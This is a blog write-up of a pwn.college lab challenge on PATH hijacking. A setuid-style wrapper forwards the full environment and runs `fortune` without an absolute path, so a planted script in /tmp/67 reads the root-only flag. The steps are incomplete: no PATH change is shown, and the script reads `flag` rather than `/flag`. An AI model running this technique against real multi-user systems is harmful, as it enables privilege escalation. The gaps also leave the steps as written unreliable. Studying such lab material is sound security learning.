---
title: "[Shell Script Security] Environment Attacks"
published: 2026-12-15
description: A practical demonstration of environment-variable attacks against privileged shell scripts.
category: STUDY
tags: [Shell]
lang: en
draft: false
---

# The Question
Most modern operating systems refuse to run scripts through `setuid`.  
Even so, on a server configured for multiple users, is it truly impossible for one user to influence another user's login scripts, or files they are not supposed to modify?

[Apple's shell scripting synopsis (link)](https://developer.apple.com/library/archive/documentation/OpenSource/Conceptual/ShellScripting/ShellScriptSecurity/ShellScriptSecurity.html#//apple_ref/doc/uid/TP40004268-CH8-SW2)

Let us take that question as our subject and examine how it can be done.

# Environment
Assume the environment is as follows.

```bash
ubuntu@first~the-transient-path:~$ ls -al /challenge/
total 16
drwxr-xr-x 1 root root 4096 Apr 22  2026 .
drwxr-xr-x 1 root root 4096 Dec 15 05:36 ..
-rwxr-xr-x 1 root root   41 Apr 22  2026 .init
-rwsr-xr-x 1 root root   65 Apr 22  2026 run
ubuntu@first~the-transient-path:~$ id
uid=1000(ubuntu) gid=1000(ubuntu) groups=1000(ubuntu),4(adm),20(dialout),24(cdrom),25(floppy),27(sudo),29(audio),30(dip),44(video),46(plugdev)
ubuntu@first~the-transient-path:~$ whoami
ubuntu
ubuntu@first~the-transient-path:~$ cat /challenge/.init 
#!/bin/sh
cp /usr/games/fortune /usr/bin
ubuntu@first~the-transient-path:~$ cat /challenge/
.init  run    
ubuntu@first~the-transient-path:~$ cat /challenge/run 
#!/usr/bin/exec-suid --real --environ=all -- /bin/sh -p

fortune
ubuntu@first~the-transient-path:~$ ls -al /flag
-r-------- 1 root root 60 Dec 15 05:36 /flag
```

Five files are in play: `fortune`, `run`, `.init`, `/flag`, and `exec-suid`.  
It is a simple challenge — become root and read the file, and the flag is yours.

# Approach
There is no usable binary to work with, and I know of no other vulnerability.  
Honestly, this sits closer to the "unknown" side of things; the subject is environment-variable abuse, after all.

The link attached above contains a section titled **Environment Attacks**.  
Since the environment variables looked like the relevant angle, I applied that technique straight away.

No elaborate planning was necessary. The conclusion was immediate:  
hijack a process that runs with root privileges and open the file from there.

Let us look at the files once more.

# File Analysis

## `.init`

```bash
# /challenge/.init

#!/bin/sh
cp /usr/games/fortune /usr/bin
```

It copies the `fortune` binary from `/usr/games/fortune` into `/usr/bin`.

## `run`

```bash
# /challenge/run

#!/usr/bin/exec-suid --real --environ=all -- /bin/sh -p

fortune
```

The first line executes `exec-suid`. However, 
<a href="https://ibb.co/F4n6sFDn"><img src="https://i.ibb.co/xq3hmN73/Screenshot-2026-12-15-at-3-05-45-PM.png" alt="Screenshot-2026-12-15-at-3-05-45-PM" border="0"></a>
as the screenshot shows, this is not an official Linux binary: it was built by **pwn.college**.  
Yes — this challenge is taken from there.

The `pwn.college` environment differs slightly from a stock Linux system (for a handful of reasons of its own), so it uses this wrapper instead of `suid`.

You were probably expecting this part to be skippable. Not quite so — you will need to read it as well.  
It is a short piece of Rust, so it should not be difficult to follow.

```rust
// lines 157-172 of main.rs
fn parse_options(args: &[String]) -> Result<getopts::Matches, getopts::Fail> {
    let mut parser = Options::new();
    parser.optflag("", "real", "Set real user and group IDs");
    parser.optmulti("", "env", "Set an environment variable", "KEY=VALUE");
    parser.optflag(
        "",
        "no-interpreter-separator",
        "Do not add a script separator",
    );
    parser.optflag(
        "",
        "preserve-script-path",
        "Pass the original trusted script path",
    );
    parser.parse(args)
}
```

The flags used in `/challenge/run` are `real` and `environ`.  
Now, what do those mean, and where is the `environ` flag defined? You can search for it until your eyes hurt (and you still will not find it). The source is short enough that you do not really have to look far.

It is a GitHub repository, so the fastest route is to inspect the commit history.  
Commit `62a82aa` contains the following, on line 32:
```rust
...
    opts.optopt("", "environ", "Environment policy: safe (default), none, or all", "MODE");
...
```
In other words, it forwards every environment variable that remains in the process.  
The upper part of `main` also shows that it reads the script file and takes its arguments from the shebang line (line 193). Put simply, it opens a shell with the permissions of the file and executes `fortune`. That is the whole mechanism.

Then let us find out what `fortune` actually is.

## `fortune`

```bash
ubuntu@first~the-transient-path:~$ fortune
Courage is resistance to fear, mastery of fear--not absence of fear.  Except a
creature be part coward it is not a compliment to say it is brave; it is merely
a loose misapplication of the word.  Consider the flea!--incomparably the
bravest of all the creatures of God, if ignorance of fear were courage.
Whether you are ...
                -- Mark Twain, "Pudd'nhead Wilson's Calendar"
ubuntu@first~the-transient-path:~$ fortune
There is no character, howsoever good and fine, but it can be destroyed by
ridicule, howsoever poor and witless.  Observe the ass, for instance: his
character is about perfect, ...
                -- Mark Twain, "Pudd'nhead Wilson's Calendar"
ubuntu@first~the-transient-path:~$ fortune
You will have good luck and overcome many hardships.
ubuntu@first~the-transient-path:~$ echo "wTF"
wTF
```

It appears to be nothing more than a program that prints random aphorisms. If you are curious, you can open it in the GDB installation that is already present and analyse it.  
I had high expectations, found nothing of interest, and will not write more about it.

Now you can see what is vulnerable here, can you not?

# Exploitation
The flaw is exactly this: `fortune` is invoked without an absolute path.  
We therefore place our own binary where the lookup begins, namely in `/tmp/67`.

```bash
# /tmp/67/fortune
#!/bin/sh
cat flag
```
Write the file as follows, then give it the executable permission and run it through `challenge/run`:
```bash
ubuntu@first~the-transient-path:~$ chmod +x /tmp/67/fortune 
ubuntu@first~the-transient-path:~$ /challenge/run 
pwn.college{redacted}
ubuntu@first~the-transient-path:~$ 
```
Once the file is executable, running it through `/challenge/run` yields the flag.  
Rather satisfying, is it not?

I will write about similar material later and link it from this post as a reference.  
+) The virus project is still under development, but writing about it is not on the agenda at the moment.
